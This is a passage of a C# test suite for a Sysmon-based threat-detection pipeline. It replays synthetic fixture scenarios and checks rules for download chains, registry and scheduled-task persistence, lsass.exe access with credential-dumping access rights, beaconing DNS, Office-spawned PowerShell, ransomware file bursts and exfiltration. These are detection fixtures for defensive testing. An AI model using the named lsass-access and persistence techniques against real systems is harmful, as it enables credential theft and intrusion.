                var timestamps = records.Select(record => System.Xml.Linq.XDocument.Parse(record.Xml).Descendants()
                    .Single(element => element.Name.LocalName == "TimeCreated").Attribute("SystemTime")!.Value)
                    .Select(DateTimeOffset.Parse).ToArray();
                True(timestamps.Length == 2 && timestamps[0] > timestamps[1],
                    "The delayed process event must be delivered after its newer network event while retaining the earlier UTC timestamp.");
            }
            await using var maxTimeCommand = reference.CreateCommand();
            maxTimeCommand.CommandText = "SELECT MAX(ts_utc) FROM events WHERE scenario_id=$id;";
            maxTimeCommand.Parameters.AddWithValue("$id", definition.Id);
            var replayNow = DateTimeOffset.Parse((string)(await maxTimeCommand.ExecuteScalarAsync() ?? throw new InvalidDataException("Scenario has no event timestamps."))).AddSeconds(1);
            var normalizer = new RecordingNormalizer(new SysmonEventNormalizer());
            var source = new ReplaySysmonSource(records);
            var bus = new CaptureBus();
            var dbPath = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-replay-" + Guid.NewGuid().ToString("N") + ".sqlite");
            IReadOnlyList<ThreatFinding> findings;
            IReadOnlyList<TelemetryGap> gaps;
            IReadOnlyList<CanonicalEvent> normalizedEvents;
            try
            {
                await using (var store = new SqliteEventStore(dbPath, TimeSpan.FromDays(30)))
                {
                    var pipeline = new ThreatMonitorPipeline(source, source, normalizer, store, new DetectionEngine(), bus, new FixedTimeProvider(replayNow));
                    await pipeline.RunAsync(CancellationToken.None);
                    findings = await store.LoadFindingsAsync();
                    gaps = await store.LoadTelemetryGapsAsync();
                    normalizedEvents = await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, 512);
                }
            }
            finally
            {
                for (var attempt = 0; attempt < 10; attempt++)
                {
                    SqliteConnection.ClearAllPools();
                    try
                    {
                        if (File.Exists(dbPath)) File.Delete(dbPath);
                        if (File.Exists(dbPath + "-wal")) File.Delete(dbPath + "-wal");
                        if (File.Exists(dbPath + "-shm")) File.Delete(dbPath + "-shm");
                        break;
                    }
                    catch (IOException)
                    {
                        if (attempt == 9) break; // Ignore transient external Windows scanner/indexer locks on %TEMP% cleanup.
                        if (attempt == 2)
                        {
                            GC.Collect();
                            GC.WaitForPendingFinalizers();
                        }
                        await Task.Delay(100);
                    }
                }
            }

            if (definition.Id == "D2-043")
                Equal(1, normalizedEvents.Count, "Duplicate delivery of a Sysmon source event must persist once.");

            foreach (var item in normalizedEvents) availableEvents.Add(item.EventType);
            foreach (var finding in findings) observedRules.Add(finding.RuleId);
            var actual = findings.Count > 0 ? "THREAT_FINDING" : gaps.Count > 0 ? "NEEDS_CONTEXT" : "OBSERVATION";
            var actualRules = string.Join(',', findings.Select(x => x.RuleId).Distinct(StringComparer.Ordinal).Order(StringComparer.Ordinal));
            var evidence = findings.SelectMany(x => x.EvidenceRefs).Distinct(StringComparer.Ordinal).Order(StringComparer.Ordinal).ToArray();
            var missing = gaps.SelectMany(x => x.MissingFields).Concat(normalizer.Rejections.Select(x => "rejected:" + x.Reason))
                .Distinct(StringComparer.Ordinal).Order(StringComparer.Ordinal).ToArray();
            var expectedOutcome = definition.ExpectedReport + (definition.ExpectedFinding ? "/finding" : "/no-finding");
            var status = "PASS";
            var explanation = findings.Count > 0 ? "Règles " + actualRules + "; preuves " + string.Join(',', evidence) :
                gaps.Count > 0 ? "Aucun verdict de menace; lacunes " + string.Join(',', missing) : "Aucun finding ni lacune de télémétrie.";

            if (!string.Equals(actual, definition.ExpectedReport, StringComparison.Ordinal)
                || (findings.Count > 0) != definition.ExpectedFinding)
            {
                status = "FAIL";
                failed++;
                explanation = $"Résultat réel {actual}/{(findings.Count > 0 ? "finding" : "no-finding")}, attendu {expectedOutcome}.";
            }
            else if (definition.Label == "benign" && findings.Count > 0 || definition.Label == "uncertain" && findings.Count > 0)
            {
                status = "FAIL";
                failed++;
            }
            else if (definition.Label == "suspicious" && findings.Count == 0)
            {
                status = "FAIL";
                failed++;
            }
            else if (definition.Label == "suspicious" && definition.ExpectedSeverityFromFindings is { } expectedSeverity &&
                findings.Any(x => !string.Equals(x.Severity.ToString(), expectedSeverity, StringComparison.OrdinalIgnoreCase)))
            {
                status = "FAIL";
                failed++;
                explanation += $"; sévérité obtenue {string.Join(',', findings.Select(x => x.Severity).Distinct())}, attendue {expectedSeverity}";
            }

            if (status != "PASS")
            {
                var eventList = string.Join(',', normalizedEvents.Select(x => x.SourceCursor ?? x.SourceEventId).Concat(normalizer.Rejections.Select(x => x.EventId)).Distinct());
                var rule = actualRules.Length == 0 ? "none" : actualRules;
                Console.WriteLine($"TRACE|scenarioId={definition.Id}|event={eventList}|rule={rule}|obtained={actual}|expected={expectedOutcome}|difference={status}|evidence={string.Join(',', evidence)}|missing={string.Join(',', missing)}|detail={explanation}");
            }
            summaries.Add((definition.Id, definition.Title, definition.Label, expectedOutcome, actual + (actualRules.Length == 0 ? "" : ":" + actualRules), status, explanation));
        }

        var passed = summaries.Count(x => x.Status == "PASS");
        var needsClarification = summaries.Count(x => x.Status == "NEEDS_CLARIFICATION");
        Console.WriteLine("SCENARIO TABLE|Scenario|Résultat attendu|Résultat obtenu|Statut|Explication");
        foreach (var row in summaries)
            Console.WriteLine($"TABLE|{row.Id} {row.Title}|{row.Label}:{row.Expected}|{row.Actual}|{row.Status}|{row.Explanation}");
        Console.WriteLine($"SCENARIO TOTALS|executed={summaries.Count}|passed={passed}|failed={failed}|needs_clarification={needsClarification}");
        var availableSourceTypes = Enum.GetValues<ThreatEventType>().ToHashSet();
        var missingSourceTypes = availableSourceTypes.Except(availableEvents).OrderBy(x => x).ToArray();
        var registeredRules = DetectionRuleCatalog.All.Select(x => x.RuleId).ToHashSet(StringComparer.Ordinal);
        var missingRules = registeredRules.Except(observedRules).Order(StringComparer.Ordinal).ToArray();
        Console.WriteLine($"COVERAGE|events={availableEvents.Count}/{availableSourceTypes.Count}|types={string.Join(',', availableEvents.OrderBy(x => x))}|uncoveredTypes={string.Join(',', missingSourceTypes)}|rules={observedRules.Count}/{registeredRules.Count}|firedRules={string.Join(',', observedRules.Order(StringComparer.Ordinal))}|unfiredRules={string.Join(',', missingRules)}");
        Equal(50, summaries.Count, "Every official scenario must run through the production pipeline.");
        Equal(0, needsClarification, "The reference set must not hide unresolved cases behind a clarification status.");
        Equal(0, failed, "Every replay outcome must match the structured reference result.");
    }

    private sealed record FixtureScenario(string Id, string Title, string Label, string ExpectedOutcome,
        string ExpectedReport, string ExpectedSeverity, bool ExpectedFinding, string? ExpectedSeverityFromFindings, string ExpectedReason);

    private static async Task<List<SysmonRecord>> LoadFixtureRecords(SqliteConnection connection, string scenarioId)
    {
        var records = new List<SysmonRecord>();
        await using var command = connection.CreateCommand();
        command.CommandText = "SELECT event_id,sequence_no,ts_utc,event_type,process,parent_process,object_path,remote_host,details_json FROM events WHERE scenario_id=$id ORDER BY sequence_no;";
        command.Parameters.AddWithValue("$id", scenarioId);
        await using var rows = await command.ExecuteReaderAsync();
        while (await rows.ReadAsync())
        {
            var eventId = rows.GetString(0);
            var sequenceNo = rows.GetInt32(1);
            var timestamp = DateTimeOffset.Parse(rows.GetString(2)).ToUniversalTime();
            var sourceType = rows.GetString(3);
            var process = rows.IsDBNull(4) ? null : rows.GetString(4);
            var parent = rows.IsDBNull(5) ? null : rows.GetString(5);
            var path = rows.IsDBNull(6) ? null : rows.GetString(6);
            var remote = rows.IsDBNull(7) ? null : rows.GetString(7);
            using var details = JsonDocument.Parse(rows.GetString(8));
            var description = details.RootElement.TryGetProperty("sequence_text", out var text) ? text.GetString() ?? "" : "";
            var xml = FixtureEventXml(scenarioId, eventId, sequenceNo, timestamp, sourceType, process, parent, path, remote, description);
            records.Add(new SysmonRecord(xml, eventId));
        }
        return records;
    }

    private static string FixtureEventXml(string scenarioId, string sourceEventId, int recordId, DateTimeOffset timestamp,
        string sourceType, string? process, string? parent, string? objectPath, string? remote, string description)
    {
        var text = StripDiacritics($"{process} {description}");
        int eventId;
        if (sourceType == "NETWORK_ACTIVITY")
            eventId = ContainsAny(text, "dns", "requetes") ? 22 : 3;
        else if (text.Contains("image load", StringComparison.OrdinalIgnoreCase)) eventId = 7;
        else if (text.Contains("processaccess", StringComparison.OrdinalIgnoreCase)) eventId = 10;
        else if (text.Contains("alteration de configuration", StringComparison.OrdinalIgnoreCase)) eventId = 16;
        else if (FixtureEventType(sourceType, process, description) == ThreatEventType.DOWNLOAD_OBSERVED) eventId = 15;
        else if (sourceType == "PROCESS_ACTIVITY") eventId = 1;
        else if (text.Contains("persistance", StringComparison.OrdinalIgnoreCase) || text.Contains("registre", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("tache", StringComparison.OrdinalIgnoreCase) || text.Contains("startup", StringComparison.OrdinalIgnoreCase)) eventId = 13;
        else if (FixtureEventType(sourceType, process, description) == ThreatEventType.SCRIPT_ACTIVITY ||
            text.Contains("lancement", StringComparison.OrdinalIgnoreCase) || text.Contains("execution", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("evenement process", StringComparison.OrdinalIgnoreCase)) eventId = 1;
        else eventId = 11;

        var processName = process ?? "unknown";
        var processPid = text.Contains("pid absent", StringComparison.OrdinalIgnoreCase) || text.Contains("sans pid", StringComparison.OrdinalIgnoreCase)
            ? (int?)null : StablePid(scenarioId, processName);
        var processGuid = processPid is null ? null : StableProcessGuid(scenarioId, processName);
        int? parentPid = parent is null ? null : StablePid(scenarioId, parent);
        var parentGuid = parent is null ? null : StableProcessGuid(scenarioId, parent);
        string Image(string? name, bool script = false)
        {
            if (script) return @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
            var safe = string.Concat((name ?? "unknown").Select(c => char.IsLetterOrDigit(c) || c is '.' or '-' or '_' ? c : '_'));
            return @"C:\Fixture\" + safe + ".exe";
        }

        var eventType = FixtureEventType(sourceType, process, description);
        var fields = new List<(string Name, string? Value)> { ("FixtureDescription", description), ("FixtureSynthetic", "true") };
        if (eventId == 1)
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName, eventType == ThreatEventType.SCRIPT_ACTIVITY)),
                ("ParentProcessId", parentPid?.ToString()), ("ParentProcessGuid", parentGuid), ("ParentImage", parent is null ? null : Image(parent)),
                ("Signed", text.Contains("non signe", StringComparison.OrdinalIgnoreCase) ? "false" : "true")]);
        }
        else if (eventId == 3)
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)),
                ("DestinationHostname", remote), ("DestinationPort", "443")]);
        }
        else if (eventId == 22)
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)), ("QueryName", remote)]);
        }
        else if (eventId == 15)
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)),
                ("TargetFilename", (objectPath ?? @"C:\Fixture\download.exe") + ":Zone.Identifier")]);
        }
        else if (eventId == 13)
        {
            var target = text.Contains("task", StringComparison.OrdinalIgnoreCase) || text.Contains("tache", StringComparison.OrdinalIgnoreCase)
                ? @"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\Fixture"
                : @"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Fixture";
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)), ("TargetObject", target)]);
        }
        else if (eventId == 16)
        {
            fields.Add(("Configuration", description));
        }
        else if (eventId == 7)
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)), ("ImageLoaded", objectPath),
                ("Signed", text.Contains("non signe", StringComparison.OrdinalIgnoreCase) ? "false" : null)]);
        }
        else if (eventId == 10)
        {
            fields.AddRange([("SourceProcessId", processPid?.ToString()), ("SourceProcessGuid", processGuid), ("SourceImage", Image(processName)),
                ("TargetProcessId", text.Contains("lsass", StringComparison.OrdinalIgnoreCase) ? StablePid(scenarioId, "lsass.exe").ToString() : null),
                ("TargetProcessGuid", text.Contains("lsass", StringComparison.OrdinalIgnoreCase) ? StableProcessGuid(scenarioId, "lsass.exe") : null),
                ("TargetImage", text.Contains("lsass", StringComparison.OrdinalIgnoreCase) ? @"C:\Windows\System32\lsass.exe" : null),
                ("GrantedAccess", text.Contains("0x1010", StringComparison.OrdinalIgnoreCase) ? "0x1010" : null)]);
        }
        else
        {
            fields.AddRange([("ProcessId", processPid?.ToString()), ("ProcessGuid", processGuid), ("Image", Image(processName)), ("TargetFilename", objectPath)]);
        }

        if (eventId is not 1 and not 10)
            fields.AddRange([("ParentProcessId", parentPid?.ToString()), ("ParentProcessGuid", parentGuid), ("ParentImage", parent is null ? null : Image(parent))]);

        var data = string.Join("", fields.Where(x => x.Value is not null).Select(x =>
            $"<Data Name=\"{x.Name}\">{System.Security.SecurityElement.Escape(x.Value!)}</Data>"));
        return $"<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><EventID>{eventId}</EventID><EventRecordID>{recordId}</EventRecordID><TimeCreated SystemTime=\"{timestamp:O}\"/></System><EventData>{data}</EventData></Event>";
    }

    private sealed class RecordingNormalizer(IEventNormalizer<SysmonRecord> inner) : IEventNormalizer<SysmonRecord>
    {
        public List<(string EventId, string Reason)> Rejections { get; } = [];
        public bool TryNormalize(SysmonRecord input, out CanonicalEvent? result, out string? rejectionReason)
        {
            var accepted = inner.TryNormalize(input, out result, out rejectionReason);
            if (!accepted) Rejections.Add((input.BookmarkXml ?? "unknown", rejectionReason ?? "unspecified"));
            return accepted;
        }
    }

    private sealed class BlockingNormalizer(IEventNormalizer<SysmonRecord> inner) : IEventNormalizer<SysmonRecord>
    {
        private readonly TaskCompletionSource _entered = new(TaskCreationOptions.RunContinuationsAsynchronously);
        private readonly ManualResetEventSlim _release = new(false);
        public Task Entered => _entered.Task;
        public void Release() => _release.Set();
        public bool TryNormalize(SysmonRecord input, out CanonicalEvent? result, out string? rejectionReason)
        {
            _entered.TrySetResult();
            if (!_release.Wait(TimeSpan.FromSeconds(5))) throw new TimeoutException("Test normalizer was not released.");
            return inner.TryNormalize(input, out result, out rejectionReason);
        }
    }

    private sealed class ReplaySysmonSource(IReadOnlyList<SysmonRecord> records) : IEventSource<SysmonRecord>, IEventSourceHealthProvider
    {
        public string Name => "Sysmon";
        public EventSourceHealth GetHealth() => new(TelemetryState.Available, 0, null, null);
        public async IAsyncEnumerable<SysmonRecord> ReadAllAsync([System.Runtime.CompilerServices.EnumeratorCancellation] CancellationToken cancellationToken)
        {
            foreach (var record in records)
            {
                cancellationToken.ThrowIfCancellationRequested();
                yield return record;
                await Task.Yield();
            }
        }
    }

    private sealed class PausingReplaySource(IReadOnlyList<SysmonRecord> records) : IEventSource<SysmonRecord>, IEventSourceHealthProvider
    {
        public string Name => "Sysmon";
        public EventSourceHealth GetHealth() => new(TelemetryState.Available, 0, null, Now);
        public async IAsyncEnumerable<SysmonRecord> ReadAllAsync([System.Runtime.CompilerServices.EnumeratorCancellation] CancellationToken cancellationToken)
        {
            foreach (var record in records)
            {
                cancellationToken.ThrowIfCancellationRequested();
                yield return record;
            }
            await Task.Delay(Timeout.InfiniteTimeSpan, cancellationToken);
        }
    }

    private sealed class CaptureBus : IInterDaemonBus
    {
        public List<InterDaemonEnvelope> Published { get; } = [];
        public ValueTask PublishAsync(InterDaemonEnvelope message, CancellationToken cancellationToken = default)
        {
            cancellationToken.ThrowIfCancellationRequested();
            Published.Add(message);
            return ValueTask.CompletedTask;
        }
    }

    private sealed class FixedTimeProvider(DateTimeOffset nowUtc) : TimeProvider
    {
        public override DateTimeOffset GetUtcNow() => nowUtc;
    }

    private static async Task EvaluateRules()
    {
        var benign = await LoadCase("D2-001");
        var noFinding = new DetectionEngine().Evaluate(benign[^1], benign, benign[^1].TimestampUtc.AddSeconds(1));
        Equal(0, noFinding.Findings.Count, "Benign developer chain must not raise a finding.");
        var supervisedAgent = await LoadCase("D2-015");
        Equal(0, new DetectionEngine().Evaluate(supervisedAgent[^1], supervisedAgent, supervisedAgent[^1].TimestampUtc.AddSeconds(1)).Findings.Count,
            "Supervised AI development activity must remain distinguishable from malicious behavior.");
        var missingSession = await LoadCase("D2-047");
        Equal(0, new DetectionEngine().Evaluate(missingSession[^1], missingSession, missingSession[^1].TimestampUtc.AddSeconds(1)).Findings.Count,
            "Missing user/session context alone must not be promoted to a threat or invented as an open session.");

        var downloadedScript = await LoadCase("D2-016");
        var finding = new DetectionEngine().Evaluate(downloadedScript[^1], downloadedScript, downloadedScript[^1].TimestampUtc.AddSeconds(1));
        True(finding.Findings.Any(x => x.RuleId == "download_chain"), "Download, interpreter, and network chain should be detected.");

        var persistence = await LoadCase("D2-018");
        var persistenceFinding = new DetectionEngine().Evaluate(persistence[^1], persistence, persistence[^1].TimestampUtc.AddSeconds(1))
            .Findings.Single(x => x.RuleId == "drop_then_persistence");
        True(persistenceFinding.EvidenceRefs.Count > 0 && persistenceFinding.EvidenceRefs.All(id => persistence.Any(x => x.EventId == id)),
            "Finding evidence references must resolve to source events.");
        True(persistenceFinding.EvidenceRefs.All(id => persistence.Single(x => x.EventId == id).EventType is
            ThreatEventType.PROCESS_STARTED or ThreatEventType.SCRIPT_ACTIVITY or ThreatEventType.PERSISTENCE_CHANGE),
            "Persistence finding evidence must identify the process and persistence observations used by the rule.");
        Equal(0, new DetectionEngine().Evaluate(persistence.First(x => x.EventType == ThreatEventType.PERSISTENCE_CHANGE),
            persistence.Where(x => x.EventType == ThreatEventType.PERSISTENCE_CHANGE).ToArray(), Now).Findings.Count,
            "Persistence observation alone must not claim a process-linked threat chain.");

        var downloadEvent = MakeEvent("download-positive", ThreatEventType.DOWNLOAD_OBSERVED, Now, processId: 77);
        var executionEvent = MakeEvent("execution-positive", ThreatEventType.PROCESS_STARTED, Now.AddSeconds(1), processId: 77);
        var networkEvent = MakeEvent("network-positive", ThreatEventType.NETWORK_CONNECTION, Now.AddSeconds(2), processId: 77);
        var downloadChain = new[] { downloadEvent, executionEvent, networkEvent };
        var downloadFinding = new DetectionEngine().Evaluate(networkEvent, downloadChain, Now.AddSeconds(3)).Findings
            .Single(x => x.RuleId == "download_chain");
        True(downloadFinding.EvidenceRefs.Contains(downloadEvent.EventId) && downloadFinding.EvidenceRefs.Contains(executionEvent.EventId) &&
            downloadFinding.EvidenceRefs.Contains(networkEvent.EventId), "Download chain finding must identify download, execution, and network evidence.");
        Equal(0, new DetectionEngine().Evaluate(downloadEvent, [downloadEvent], Now.AddSeconds(1)).Findings.Count,
            "A download observation without execution or corroboration must not be a finding.");

        var networkOnly = MakeEvent("network-only", ThreatEventType.NETWORK_CONNECTION, Now, processId: 91);
        Equal(0, new DetectionEngine().Evaluate(networkOnly, [networkOnly], Now.AddSeconds(1)).Findings.Count,
            "A network connection alone must not be labeled suspicious.");
        var imageLoadXml = EventXml(7, 116, "ImageLoaded", @"C:\Users\Public\unsigned.dll",
            ("Image", @"C:\Program Files\Fixture\host.exe"), ("ProcessId", "116"), ("Signed", "false"));
        True(new SysmonEventNormalizer().TryNormalize(new(imageLoadXml, null), out var unsignedImageLoad, out _),
            "Unsigned Sysmon image load should normalize for the detection check.");
        var imageLoadNetwork = MakeEvent("image-load-network", ThreatEventType.NETWORK_CONNECTION, Now.AddSeconds(1), processId: 116);
        var imageFinding = new DetectionEngine().Evaluate(imageLoadNetwork, [unsignedImageLoad!, imageLoadNetwork], Now.AddSeconds(2))
            .Findings.Single(x => x.RuleId == "unusual_image_load");
        True(imageFinding.EvidenceRefs.Contains(unsignedImageLoad!.EventId) && imageFinding.EvidenceRefs.Contains(imageLoadNetwork.EventId),
            "Unusual image-load finding must cite the loaded image and same-process corroboration.");
        Equal(0, new DetectionEngine().Evaluate(unsignedImageLoad!, [unsignedImageLoad!], Now.AddSeconds(1)).Findings.Count,
            "An unsigned module load without corroborating activity must not independently produce a finding.");
        var accessXml = EventXml(10, 117, "SourceImage", @"C:\Tools\observer.exe", ("SourceProcessId", "117"),
            ("TargetImage", @"C:\Windows\System32\lsass.exe"), ("GrantedAccess", "0x1010"));
        True(new SysmonEventNormalizer().TryNormalize(new(accessXml, null), out var processAccess, out _),
            "Sensitive process access should normalize for the detection check.");
        var accessNetwork = MakeEvent("access-network", ThreatEventType.NETWORK_CONNECTION, Now.AddSeconds(1), processId: 117);
        var accessFinding = new DetectionEngine().Evaluate(accessNetwork, [processAccess!, accessNetwork], Now.AddSeconds(2))
            .Findings.Single(x => x.RuleId == "sensitive_process_access");
        True(accessFinding.EvidenceRefs.Contains(processAccess!.EventId) && accessFinding.EvidenceRefs.Contains(accessNetwork.EventId),
            "Sensitive process access finding must cite the access event and same-process corroboration.");
        Equal(0, new DetectionEngine().Evaluate(processAccess!, [processAccess!], Now.AddSeconds(1)).Findings.Count,
            "Sensitive process access without corroboration must not independently produce a finding.");
        var dnsQueries = Enumerable.Range(0, 5).Select(i => MakeEvent("dns-repeat-" + i, ThreatEventType.DOMAIN_QUERY,
            Now.AddSeconds(i * 5), processId: 701, remote: "beacon.example.test.")).ToArray();
        var dnsFinding = new DetectionEngine().Evaluate(dnsQueries[^1], dnsQueries, Now.AddSeconds(30)).Findings
            .Single(x => x.RuleId == "repeated_dns");
        Equal(5, dnsFinding.EvidenceRefs.Count, "Repeated DNS finding must cite each qualifying query event.");
        Equal(0, new DetectionEngine().Evaluate(dnsQueries[0], [dnsQueries[0]], Now.AddSeconds(1)).Findings.Count,
            "One DNS query must not become an isolated threat verdict.");
        var parent = MakeEvent("parent-office", ThreatEventType.PROCESS_STARTED, Now, processId: 500, image: @"C:\Program Files\Office\WINWORD.EXE");
        var childScript = MakeEvent("child-script", ThreatEventType.SCRIPT_ACTIVITY, Now.AddSeconds(1), processId: 501, parentId: 500, image: @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        var scriptChain = new[] { parent, childScript };
        var scriptFinding = new DetectionEngine().Evaluate(childScript, scriptChain, Now.AddSeconds(2)).Findings
            .Single(x => x.RuleId == "script_child");
        True(scriptFinding.EvidenceRefs.Contains(parent.EventId) && scriptFinding.EvidenceRefs.Contains(childScript.EventId),
            "Script finding must link its parent and child process evidence.");

        var burst = await LoadCase("D2-019");
        var burstFinding = new DetectionEngine().Evaluate(burst[^1], burst, burst[^1].TimestampUtc.AddSeconds(1)).Findings
            .Single(x => x.RuleId == "file_burst");
        Equal(ThreatSeverity.high, burstFinding.Severity, "Ransomware fixture severity must follow its structured expected severity.");
        var ransomware = await LoadCase("D2-035");
        True(new DetectionEngine().Evaluate(ransomware[^1], ransomware, ransomware[^1].TimestampUtc.AddSeconds(1))
            .Findings.Any(x => x.RuleId == "file_burst"), "Synthetic sandbox ransomware behavior should match a deterministic rule.");
        var exfiltration = await LoadCase("D2-032");
        var exfiltrationResult = new DetectionEngine().Evaluate(exfiltration[^1], exfiltration, exfiltration[^1].TimestampUtc.AddSeconds(1));
        True(exfiltrationResult.Findings.Any(x => x.RuleId == "network_corroboration"),
            "Synthetic file access followed by a network event should produce the expected network correlation.");
        True(exfiltrationResult.Findings.All(x => x.RuleId != "script_child"),
            "A parent process name alone must not turn the exfiltration fixture into a script-child detection.");

        var duplicateCase = await LoadCase("D2-016");
        var duplicateEngine = new DetectionEngine();
        var first = duplicateEngine.Evaluate(duplicateCase[^1], duplicateCase, duplicateCase[^1].TimestampUtc.AddSeconds(1));
        var second = duplicateEngine.Evaluate(duplicateCase[^1], duplicateCase, duplicateCase[^1].TimestampUtc.AddSeconds(1));
        True(first.Findings.Count > 0 && second.Findings.Count == 0, "Identical evidence must not produce duplicate findings.");
    }

    private static async Task EvaluateTelemetryGaps()
    {
        var ambiguous = await LoadCase("D2-036");
        var result = new DetectionEngine().Evaluate(ambiguous[^1], ambiguous, ambiguous[^1].TimestampUtc.AddSeconds(1));
        True(result.Gaps.Count > 0, "Missing process command/parent context should produce a telemetry gap.");
        Equal(0, result.Findings.Count, "Incomplete context must not confirm a threat.");

        var health = new TelemetryHealthMonitor(TimeSpan.FromSeconds(30));
        var absent = health.Evaluate("Sysmon", new EventSourceHealth(TelemetryState.Unavailable, 0, null, null), Now);
        True(absent is not null && absent.Source == "Sysmon", "Unavailable telemetry source must raise TELEMETRY_GAP.");
        Equal(TelemetryState.Unavailable, TelemetryHealthMonitor.ClassifySourceState(false, null),
            "A disconnected watcher must remain unavailable.");
        Equal(TelemetryState.Degraded, TelemetryHealthMonitor.ClassifySourceState(true, "transient error"),
            "An active watcher with an unresolved source error must remain degraded.");
        Equal(TelemetryState.Available, TelemetryHealthMonitor.ClassifySourceState(true, null),
            "A recovered watcher with no active error must become available.");
        var dropped = health.Evaluate("Sysmon", new EventSourceHealth(TelemetryState.Degraded, 4, null, Now), Now);
        Equal(4L, dropped!.DroppedCount, "Dropped event count must be preserved.");
        True(health.Evaluate("Sysmon", new EventSourceHealth(TelemetryState.Available, 4, null, Now), Now) is null,
            "Historical dropped-count totals must not keep a recovered, fresh source degraded or re-emit the same loss.");
        True(health.Evaluate("Sysmon", new EventSourceHealth(TelemetryState.Available, 0, null, Now.AddMinutes(-2)), Now) is not null,
            "Stale telemetry must be reported rather than treated as evidence of no activity.");

        var download = MakeEvent("partial-download", ThreatEventType.DOWNLOAD_OBSERVED, Now, processId: 72);
        var execution = MakeEvent("partial-execution", ThreatEventType.PROCESS_STARTED, Now.AddSeconds(1), processId: 72);
        var script = MakeEvent("partial-script", ThreatEventType.SCRIPT_ACTIVITY, Now.AddSeconds(2), processId: 72,
            fields: new Dictionary<string, string> { ["fixtureDescription"] = "capteur réseau indisponible" });
        var partial = new DetectionEngine().Evaluate(script, [download, execution, script], Now.AddSeconds(3));
        var partialFinding = partial.Findings.Single(x => x.RuleId == "download_chain");
        True(partialFinding.EvidenceRefs.Contains(download.EventId) && partialFinding.EvidenceRefs.Contains(execution.EventId) &&
            partialFinding.EvidenceRefs.Contains(script.EventId), "Partial correlation must preserve each actually observed stage.");
        True(partialFinding.MissingTelemetry.Contains("networkSensor") &&
            !partialFinding.EvidenceRefs.Any(id => id.StartsWith("invented-network", StringComparison.Ordinal)),
            "A known missing network sensor must leave the chain explicitly partial without inventing network evidence.");
    }

    private static async Task PipelineResilience()
    {
        Equal(FixtureEventType("FILE_OR_SYSTEM_ACTIVITY", null, "téléchargement marqué internet"),
            FixtureEventType("FILE_OR_SYSTEM_ACTIVITY", null, "tÃ©lÃ©chargement marquÃ© internet"),
            "Fixture event classification must survive common UTF-8-as-Latin-1 mojibake.");
        var path = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-resilience-" + Guid.NewGuid().ToString("N") + ".sqlite");
        try
        {
            var first = EventXml(11, 901, "TargetFilename", @"C:\Fixture\first.bin", ("ProcessId", "91"));
            var near = EventXml(11, 902, "TargetFilename", @"C:\Fixture\near.bin", ("ProcessId", "91"));
            var afterBad = EventXml(11, 903, "TargetFilename", @"C:\Fixture\after-bad.bin", ("ProcessId", "91"));
            var source = new ReplaySysmonSource([
                new(first, "cursor-901"), new(first, "cursor-901"), new(near, "cursor-902"),
                new("<Event><broken", "poison-cursor"), new("<Event><broken", "poison-cursor"),
                new("", null, "Simulated temporary Sysmon source outage"),
                new("", null, "Simulated temporary Sysmon source outage"),
                new(afterBad, "cursor-903"),
                new("", null, "Simulated second Sysmon source outage"),
                new("", null, "Simulated second Sysmon source outage"),
                new(EventXml(11, 904, "TargetFilename", @"C:\Fixture\after-recovery.bin", ("ProcessId", "91")), "cursor-904")
            ]);
            var bus = new CaptureBus();
            await using var store = new SqliteEventStore(path, TimeSpan.FromDays(1));
            await new ThreatMonitorPipeline(source, source, new SysmonEventNormalizer(), store,
                new DetectionEngine(), bus, new FixedTimeProvider(Now)).RunAsync(CancellationToken.None);

            var events = await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, 20);
            Equal(4, events.Count, "A single malformed input must not interrupt following valid events; exact duplicates stay deduplicated.");
            True(events.Any(x => x.SourceEventId == "902"), "A nearby event with a distinct telemetry ID must remain distinct.");
            Equal("cursor-904", await store.LoadCursorAsync("Sysmon"), "The cursor must advance after a controlled poison-record rejection.");
            var gaps = await store.LoadTelemetryGapsAsync();
            Equal(3, gaps.Count, "A malformed record and two distinct outage episodes must each produce one gap.");
            True(gaps.Any(x => x.MissingFields.Contains("normalizedEvent")), "Malformed observed input must identify normalization as unavailable.");
            var outageGaps = gaps.Where(x => x.MissingFields.Contains("source_available")).ToArray();
            Equal(2, outageGaps.Length, "Repeated errors during one outage must not multiply gaps, while a later outage is separately reported.");
            Equal(2, outageGaps.Select(x => x.GapId).Distinct(StringComparer.Ordinal).Count(),
                "Separate outage episodes must retain distinct gap identities.");
            True(!gaps.Any(x => x.DroppedCount > 0), "A rejected malformed event is not a confirmed collector drop.");
        }
        finally
        {
            SqliteConnection.ClearAllPools();
            if (File.Exists(path)) File.Delete(path);
            if (File.Exists(path + "-wal")) File.Delete(path + "-wal");
            if (File.Exists(path + "-shm")) File.Delete(path + "-shm");
        }
    }

    private static async Task ContinuousPipelineLifecycle()
    {
        var path = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-lifecycle-" + Guid.NewGuid().ToString("N") + ".sqlite");
        try
        {
            await using var store = new SqliteEventStore(path, TimeSpan.FromDays(1));
            var interruptedRecord = new SysmonRecord(
                EventXml(11, 950, "TargetFilename", @"C:\Fixture\interrupted.bin", ("ProcessId", "950")), "lifecycle-950");
            var blockingNormalizer = new BlockingNormalizer(new SysmonEventNormalizer());
            var interruptedSource = new ReplaySysmonSource([interruptedRecord]);
            using (var stopDuringWork = new CancellationTokenSource())
            {
                var interruptedRun = Task.Run(() => new ThreatMonitorPipeline(interruptedSource, interruptedSource,
